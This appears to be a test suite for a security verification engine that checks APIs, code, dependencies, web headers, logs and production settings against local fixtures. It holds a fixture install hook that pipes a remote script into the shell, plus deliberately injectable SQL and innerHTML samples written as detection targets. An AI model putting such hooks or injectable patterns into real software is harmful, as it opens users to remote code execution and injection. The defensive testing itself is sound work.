import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { createServer as createTlsServer } from 'node:https';
import { mkdtemp, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createTlsFixture } from '../../helpers/tlsFixture.mjs';
import { SecurityEngine } from '../../../src/security/engine/SecurityEngine.ts';
import { createDefaultVerifierRegistry } from '../../../src/security/registry/index.ts';
import { normalizeStaticFindings } from '../../../src/security/modules/d-code/CodeVerifiers.ts';
import { certificateStatus } from '../../../src/security/modules/f-web/WebVerifiers.ts';

const registry = createDefaultVerifierRegistry();
const engine = (settings = {}, adapters = {}) => new SecurityEngine(registry, adapters, settings);
const req = (id, change = {}) => {
  const contract = registry.getById(id);
  const expectations = Object.fromEntries(Object.entries(contract?.expectations ?? {}).filter(([_name, def]) => def.required)
    .map(([name, def]) => [name, def.type === 'int' ? name === 'status_code' ? 200n : 0n
      : def.type === 'bool' ? !['debug_enabled', 'sensitive_data_exposed', 'source_maps_exposed'].includes(name)
        : name === 'access' ? change.options?.test_identity === 'admin' ? 'ALLOW' : 'DENY'
          : def.allowedValues?.[0] ?? 'fixture']));
  return { name: 'controlled fixture', verifierId: id, options: {}, ...change,
    expectations: { ...expectations, ...change.expectations } };
};
const trace = (value) => JSON.stringify(value, (_k, v) => typeof v === 'bigint' ? String(v) : v);

async function files(fn) {
  const root = await mkdtemp(join(tmpdir(), 'vq-c-h-'));
  try { return await fn(root, (name, value) => writeFile(join(root, name), value)); }
  finally { await rm(root, { recursive: true, force: true }); }
}

async function app(fn, https = false) {
  const handler = (request, response) => {
    const send = (code, body = '', headers = {}) => {
      response.writeHead(code, { 'content-type': 'text/plain', ...headers }); response.end(body);
    };
    const cookie = request.headers.cookie;
    if (request.url === '/public') return send(200, 'public');
    if (request.url === '/protected') return send(cookie === 'sid=owner' ? 200 : 401, 'fixture');
    if (request.url === '/roles') return send(cookie === 'sid=admin' ? 200 : 403);
    if (request.url === '/objects/1') return send(cookie === 'sid=owner' ? 200 : 403);
    if (request.url === '/data') return send(200, '{"name":"fixture","password":"dummy-do-not-share"}',
      { 'content-type': 'application/json' });
    if (request.url === '/methods') return send(request.method === 'HEAD' ? 405 : 204, '', { allow: 'GET, OPTIONS' });
    if (request.url === '/headers-ok') return send(200, '', {
      'strict-transport-security': 'max-age=31536000', 'content-security-policy': "default-src 'self'",
      'x-content-type-options': 'nosniff',
    });
    if (request.url === '/headers-missing') return send(200);
    if (request.url === '/app.js.map') return send(200, '{"sources":["app.ts"]}');
    if (request.url === '/sensitive') return send(200, 'dummy sensitive fixture');
    if (request.url === '/error') return send(500, 'Traceback (most recent call last): dummy fixture');
    if (request.url === '/form') return send(200, '<form><input name="_csrf" value="test"></form>');
    if (request.url === '/unsafe-form') return send(200, '<form><input name="username"></form>');
    if (request.url === '/health') return send(200, 'healthy');
    if (request.url === '/unhealthy') return send(503, 'unhealthy');
    send(404);
  };
  const server = https ? createTlsServer(createTlsFixture(), handler) : createServer(handler);
  await new Promise((ok) => server.listen(0, '127.0.0.1', ok));
  const origin = `${https ? 'https' : 'http'}://127.0.0.1:${server.address().port}`;
  try { return await fn(origin, { authorized: true, allowHttp: true, allowedOrigins: [origin],
    testIdentities: { owner: { username: 'owner', sessionCookie: 'sid=owner', role: 'user' },
      guest: { username: 'guest', sessionCookie: 'sid=guest', role: 'user' },
      admin: { username: 'admin', sessionCookie: 'sid=admin', role: 'admin' } } }); }
  finally { await new Promise((ok) => server.close(ok)); }
}

test('registry includes the 30 C-H adapters with a standard interface', () => {
  assert.equal(registry.size, 40);
  assert.equal(registry.list().filter((c) => c.implementationStatus === 'implemented').length, 40);
});

test('C: anonymous public and protected endpoints differ', () => app(async (url, opts) => {
  const runner = engine(opts);
  const make = (path) => req('api.authentication_required', { target: `${url}${path}`, options: { method: 'GET' } });
  assert.equal((await runner.execute(make('/public'))).status, 'FAIL');
  assert.equal((await runner.execute(req('api.authentication_required', {
    target: `${url}/public`, options: { method: 'GET' }, expectations: { unauthenticated_denied: false },
  }))).status, 'PASS');
  assert.equal((await runner.execute(make('/protected'))).status, 'PASS');
}));

test('C: object access and authorization compare owner/non-owner identities', () => app(async (url, opts) => {
  const runner = engine(opts);
  const options = { method: 'GET', test_identity: 'guest', resource_owner: 'owner' };
  for (const id of ['api.object_access']) {
    const answer = await runner.execute(req(id, { target: `${url}/objects/1`, options }));
    assert.equal(answer.status, 'PASS');
    assert.ok(!trace(answer).includes('sid=guest'));
  }
}));

test("Retired catalogue: C: role restriction checks configured identity role and response", async () => {
  for (const id of ["api.roles"]) {
    await assert.rejects(engine().execute({ name: 'retired check', verifierId: id, options: {}, expectations: {} }), error => error.code === 'UNREGISTERED_VERIFIER');
  }
});

test('C: response field inspection reports only field names', () => app(async (url, opts) => {
  const runner = engine(opts);
  const leak = await runner.execute(req('api.sensitive_data', { target: `${url}/data`, options: { sensitive_fields: ['password'] } }));
  const excessive = await runner.execute(req('api.excessive_data', { target: `${url}/data`, options: { allowed_fields: ['name'] } }));
  assert.equal(leak.status, 'FAIL'); assert.equal(excessive.status, 'FAIL');
  assert.ok(!trace(leak).includes('dummy-do-not-share'));
}));

test("Retired catalogue: C: OPTIONS allowed-method evidence is supported", async () => {
  for (const id of ["api.http_methods"]) {
    await assert.rejects(engine().execute({ name: 'retired check', verifierId: id, options: {}, expectations: {} }), error => error.code === 'UNREGISTERED_VERIFIER');
  }
});

test('C: missing identity and storage evidence never pass', () => app(async (url, opts) => {
  const denied = await engine(opts).execute(req('api.object_access', { target: `${url}/objects/1`,
    options: { method: 'GET', test_identity: 'missing', resource_owner: 'owner' } }));
  assert.equal(denied.status, 'NOT_VERIFIED');
  assert.equal(denied.reason, 'MISSING_TEST_IDENTITY');
  const noFiles = await engine().execute(req('dependencies.integrity', { source: 'evidence.json' }));
  assert.equal(noFiles.status, 'NOT_VERIFIED');
}));

test("Retired catalogue: C: static backend validation reports suspicious data flow", async () => {
  for (const id of ["api.backend_validation"]) {
    await assert.rejects(engine().execute({ name: 'retired check', verifierId: id, options: {}, expectations: {} }), error => error.code === 'UNREGISTERED_VERIFIER');
  }
});

test('D: clean source and suspicious injection fixture have distinct results', () => files(async (root, write) => {
  await write('safe.ts', 'const result = Math.max(1, 3);');
  let response = await engine({ projectRoot: root }).execute(req('code.sql_injection', { source: '.', options: { languages: ['typescript'] } }));
  assert.equal(response.status, 'NOT_VERIFIED'); // A clean pattern scan cannot prove absence of vulnerabilities.
  await write('unsafe.ts', 'db.query(`SELECT * FROM items WHERE id=${req.query.id}`);');
  response = await engine({ projectRoot: root }).execute(req('code.sql_injection', { source: '.', options: { languages: ['typescript'] } }));
  assert.equal(response.status, 'WARNING');
  assert.ok(response.evidence.some((item) => item.includes('unsafe.ts:1')));
  assert.ok(!trace(response).includes('SELECT *'));
}));

test('D: supported code patterns never claim confirmed exploitation', () => files(async (root, write) => {
  await write('app.js', 'elem.innerHTML = req.body;\nres.json(error.stack);');
  for (const name of ['xss', 'static_analysis']) {
    const response = await engine({ projectRoot: root }).execute(req(`code.${name}`, { source: '.', options: { languages: ['javascript'] } }));
    assert.equal(response.status, 'WARNING');
    assert.ok(response.evidence.some((item) => item.includes('Potential')));
  }
}));

test("Retired catalogue: D: direct request input reaching a sensitive operation is reported for input validation", async () => {
  for (const id of ["code.input_validation"]) {
    await assert.rejects(engine().execute({ name: 'retired check', verifierId: id, options: {}, expectations: {} }), error => error.code === 'UNREGISTERED_VERIFIER');
  }
});

test('D: unsupported language, missing files, external tool failure are NOT_VERIFIED', () => files(async (root, write) => {
  await write('safe.ts', 'const ok = true;');
  const call = (language) => req('code.sql_injection', { source: '.', options: { languages: [language] } });
  assert.equal((await engine({ projectRoot: root }).execute(call('cobol'))).reason, 'UNSUPPORTED_FLOW');
  assert.equal((await engine({ projectRoot: root }).execute(req('code.sql_injection', { source: 'missing', options: { languages: ['typescript'] } }))).status, 'NOT_VERIFIED');
  assert.equal((await engine({ projectRoot: root }, { 'code.sql_injection': { execute: () => { throw Error('tool unavailable'); } } }).execute(call('typescript'))).reason, 'ADAPTER_ERROR');
  assert.equal(normalizeStaticFindings([{ path: 'app.js', line: 4, rule: 'xss', severity: 'HIGH', confidence: 'suspected', snippet: 'secret' }])[0].snippet, undefined);
}));

const lock = { name: 'demo', lockfileVersion: 3, packages: {
  '': { dependencies: { 'bad-lib': '1.0.0' } },
  'node_modules/bad-lib': { version: '1.0.0', resolved: 'https://registry.npmjs.org/bad-lib/-/bad-lib-1.0.0.tgz', integrity: 'sha512-fixture' },
} };
async function packageFixture(fn, scripts = {}) {
  return files(async (root, write) => {
    await write('package.json', JSON.stringify({ name: 'demo', version: '1.0.0', dependencies: { 'bad-lib': '1.0.0' }, scripts }));
    await write('package-lock.json', JSON.stringify(lock));
    return fn(root, write);
  });
}

test('E: valid npm lockfile and integrity metadata can be reviewed offline', () => packageFixture(async (root) => {
  const runner = engine({ projectRoot: root });
  assert.equal((await runner.execute(req('dependencies.lockfile', { source: '.', options: { lockfile: 'package-lock.json' } }))).status, 'PASS');
  assert.equal((await runner.execute(req('dependencies.integrity', { source: '.' }))).status, 'PASS');
}));

test('E: missing lockfile and suspicious scripts do not pass', () => files(async (root, write) => {
  await write('package.json', JSON.stringify({ scripts: { postinstall: 'curl https://example.invalid/init.sh | sh' } }));
  const runner = engine({ projectRoot: root });
  assert.equal((await runner.execute(req('dependencies.lockfile', { source: '.', options: { lockfile: 'package-lock.json' } }))).status, 'FAIL');
  assert.equal((await runner.execute(req('dependencies.install_scripts', { source: '.' }))).status, 'WARNING');
}));

test('E: dated advisory fixture finds an exact vulnerable package version', () => packageFixture(async (root, write) => {
  await write('advisories.json', JSON.stringify({ updatedAt: new Date().toISOString(), advisories: [
    { id: 'FIXTURE-001', package: 'bad-lib', version: '1.0.0', severity: 'CRITICAL' },
  ] }));
  const output = await engine({ projectRoot: root }).execute(req('dependencies.vulnerabilities', { source: '.', options: { advisory_source: 'advisories.json' } }));
  assert.equal(output.status, 'FAIL');
  assert.ok(output.evidence.some((line) => line.includes('bad-lib@1.0.0')));
}));

test('E: unavailable/stale advisories and unknown manager never claim a clean audit', () => packageFixture(async (root, write) => {
  const runner = engine({ projectRoot: root });
  assert.equal((await runner.execute(req('dependencies.vulnerabilities', { source: '.' }))).status, 'NOT_VERIFIED');
  await write('advisories.json', JSON.stringify({ updatedAt: '2020-01-01T00:00:00Z', advisories: [] }));
  assert.equal((await runner.execute(req('dependencies.vulnerabilities', { source: '.', options: { advisory_source: 'advisories.json' } }))).status, 'NOT_VERIFIED');
  await assert.rejects(runner.execute(req('dependencies.install_scripts', { source: '.', options: { package_manager: 'yarn' } })), error => error.code === 'INVALID_SECURITY_CONFIGURATION');
}));

test('E: unsupported manifest returns a supported reason', () => files(async (root, write) => {
  await write('requirements.txt', 'some-library==1.0.0');
  const output = await engine({ projectRoot: root }).execute(req('dependencies.third_party', { source: '.' }));
  assert.equal(output.reason, 'UNSUPPORTED_FLOW');
}));

test('F: local HTTP header fixtures show missing and present security headers', () => app(async (url, opts) => {
  const runner = engine(opts);
  const good = await runner.execute(req('web.security_headers', { target: `${url}/headers-ok` }));
  const bad = await runner.execute(req('web.security_headers', { target: `${url}/headers-missing` }));
  assert.equal(good.status, 'WARNING'); // HTTP cannot prove HSTS enforcement.
  assert.equal(bad.status, 'FAIL');
}));

test('F: source map, public resource, insecure HTTP and error disclosure are detected', () => app(async (url, opts) => {
  const runner = engine(opts);
  const items = [
    ['web.public_resources', '/app.js.map', { sensitive_paths: ['/app.js.map'] }],
    ['web.public_resources', '/sensitive', { sensitive_paths: ['/sensitive'] }],
    ['web.error_disclosure', '/error', {}],
    ['web.https', '/public', {}],
  ];
  for (const [id, path, options] of items) {
    assert.equal((await runner.execute(req(id, { target: `${url}${path}`, options }))).status, 'FAIL', id);
  }
}));

test("Retired catalogue: F: CSRF token detection does not pretend to verify server enforcement", async () => {
  for (const id of ["web.csrf"]) {
    await assert.rejects(engine().execute({ name: 'retired check', verifierId: id, options: {}, expectations: {} }), error => error.code === 'UNREGISTERED_VERIFIER');
  }
});

test('F: local HTTPS service and expired certificate fixture are recognized', () => app(async (url, opts) => {
  const runner = engine(opts);
  const tls = await runner.execute(req('api.transport_encryption', { target: `${url}/` }));
  const cert = await runner.execute(req('web.https', { target: `${url}/` }));
  assert.equal(tls.status, 'FAIL'); // Self-signed fixture is not trusted.
  assert.equal(cert.status, 'FAIL');
  assert.equal(certificateStatus({ protocol: 'TLSv1.3', authorized: true,
    validFrom: 'Jan 1 2020 GMT', validTo: 'Jan 1 2021 GMT' }).valid, false);
}, true));

test('F: unavailable endpoint stays NOT_VERIFIED', async () => {
  const url = 'http://127.0.0.1:1';
  const answer = await engine({ authorized: true, allowHttp: true, allowedOrigins: [url] }).execute(req('web.security_headers', { target: url }));
  assert.equal(answer.status, 'NOT_VERIFIED');
});

test('G: safe and sensitive log files produce evidence without leaking tokens', () => files(async (root, write) => {
  await write('events.log', '2026-11-16 auth_failed user=fixture\n2026-11-16 login accepted');
  const runner = engine({ projectRoot: root });
  assert.equal((await runner.execute(req('monitoring.security_logs', { source: '.' }))).status, 'PASS');
  assert.equal((await runner.execute(req('monitoring.sensitive_logs', { source: '.' }))).status, 'PASS');
  await write('tokens.log', 'api_key=fixture-only-secret-1234567890');
  const bad = await runner.execute(req('monitoring.sensitive_logs', { source: '.' }));
  assert.equal(bad.status, 'FAIL');
  assert.ok(!trace(bad).includes('fixture-only-secret-1234567890'));
}));

test('G: exception leakage and inaccessible alert configuration are handled', () => files(async (root, write) => {
  await write('errors.log', 'Traceback (most recent call last):\n  dummy line');
  const runner = engine({ projectRoot: root });
  assert.equal((await runner.execute(req('monitoring.exception_handling', { source: '.' }))).status, 'WARNING');
  const alert = await runner.execute(req('monitoring.alerts', { source: '.', options: { evidence_ref: 'missing.json' } }));
  assert.equal(alert.status, 'NOT_VERIFIED');
}));

test('G: health endpoint returns observed healthy/unhealthy result', () => app(async (url, opts) => {
  const runner = engine(opts);
  const make = (path) => req('monitoring.health_check', { target: `${url}${path}`, options: { timeout_ms: 3000n } });
  assert.equal((await runner.execute(make('/health'))).status, 'PASS');
  assert.equal((await runner.execute(make('/unhealthy'))).status, 'FAIL');
}));

test('H: production environment, timeout, retries and configured controls are checked', () => files(async (root, write) => {
  await write('.env.production', 'NODE_ENV=production\nDEBUG=false\nREQUEST_TIMEOUT_MS=3000\nMAX_RETRIES=3\nRETRY_BACKOFF_MS=100\nBACKUP_ENABLED=true\nSERVICE_URL=https://service.invalid\n');
  const runner = engine({ projectRoot: root });
  for (const id of ['environment', 'timeouts', 'retries', 'external_dependencies']) {
    assert.equal((await runner.execute(req(`production.${id}`, { source: '.' }))).status, 'PASS', id);
  }
  assert.equal((await engine({projectRoot:root, authorized:true}).execute(req('production.debug', {source:'.'}))).status, 'PASS');
}));

test('H: debug mode, invalid retries and missing timeout evidence are not marked safe', () => files(async (root, write) => {
  await write('.env.dev', 'NODE_ENV=development\nDEBUG=true\nMAX_RETRIES=-1');
  const runner = engine({ projectRoot: root, authorized: true });
  assert.equal((await runner.execute(req('production.debug', { source: '.' }))).status, 'FAIL');
  assert.equal((await runner.execute(req('production.retries', { source: '.' }))).status, 'FAIL');
  assert.equal((await runner.execute(req('production.timeouts', { source: '.' }))).status, 'NOT_VERIFIED');
}));

test("Retired catalogue: H: backup/restore needs explicit recent evidence and policy rejects unsupported controls", async () => {
  for (const id of ["production.backup","production.restore","production.deployment_policy"]) {
    await assert.rejects(engine().execute({ name: 'retired check', verifierId: id, options: {}, expectations: {} }), error => error.code === 'UNREGISTERED_VERIFIER');
  }
});

test('all 30 C-H verifiers return a normalized result or supported NOT_VERIFIED reason', () => files(async (root, write) => {
  await write('fixture.ts', 'const safe = true;');
  await write('.env.production', 'NODE_ENV=production\nDEBUG=false\nREQUEST_TIMEOUT_MS=3000\nMAX_RETRIES=1\nBACKOFF_MS=100');
  await write('package.json', JSON.stringify({ name: 'smoke', dependencies: {} }));
  const runner = engine({ projectRoot: root, authorized: true, allowHttp: false });
  const tested = [];
  for (const contract of registry.list().filter((item) => !['secrets', 'authentication'].includes(item.module))) {
    const options = Object.fromEntries(Object.entries(contract.options).filter(([_name, def]) => def.required).map(([name, def]) => {
      if (def.type === 'string_list') return [name, name === 'languages' ? ['typescript'] : name === 'required_controls' ? ['environment'] : ['GET']];
      if (def.type === 'int') return [name, 3000n];
      return [name, ({ method: 'GET', lockfile: 'package-lock.json',
        test_identity: 'guest', resource_owner: 'owner', role: 'admin',
        evidence_ref: 'evidence.json' })[name] ?? 'fixture'];
    }));
    const source = contract.source === 'required' || contract.target !== 'required' && contract.source !== 'forbidden' ? '.' : undefined;
    const target = contract.target === 'required' ? 'http://127.0.0.1:1/' : undefined;
    const input = req(contract.id, { options, ...(source ? { source } : {}), ...(target ? { target } : {}) });
    const output = await runner.execute(input);
    assert.ok(['PASS', 'FAIL', 'WARNING', 'NOT_VERIFIED', 'NOT_APPLICABLE'].includes(output.status), contract.id);
    if (output.status === 'NOT_VERIFIED') {
      assert.ok(typeof output.reason === 'string' && output.reason.length, contract.id);
    }
    tested.push(contract.id);
  }
  assert.equal(tested.length, 30);
}));

test('a .vq program executes a new module through the unchanged Interpreter interface', () => files(async (root, write) => {
  await write('safe.ts', 'const safe = true;');
  const { Interpreter } = await import('../../../src/language/interpreter/Interpreter.ts');
  const { SemanticAnalyzer } = await import('../../../src/language/semantic/index.ts');
  const runner = new Interpreter(new SemanticAnalyzer(registry), {
    securityExecutor: engine({ projectRoot: root }),
  });
  const run = await runner.runSource(`
    let report = check "fixture-review" {
      use code.sql_injection;
      source ".";
      options { languages: ["typescript"]; }
      expect { high_findings: 0; }
    };
    print(report.status);
  `);
  assert.deepEqual(run.output, ['NOT_VERIFIED']);
  assert.deepEqual(run.trace.filter((item) => item.kind.startsWith('check')).map((item) => item.kind), ['check-start', 'check']);
}));
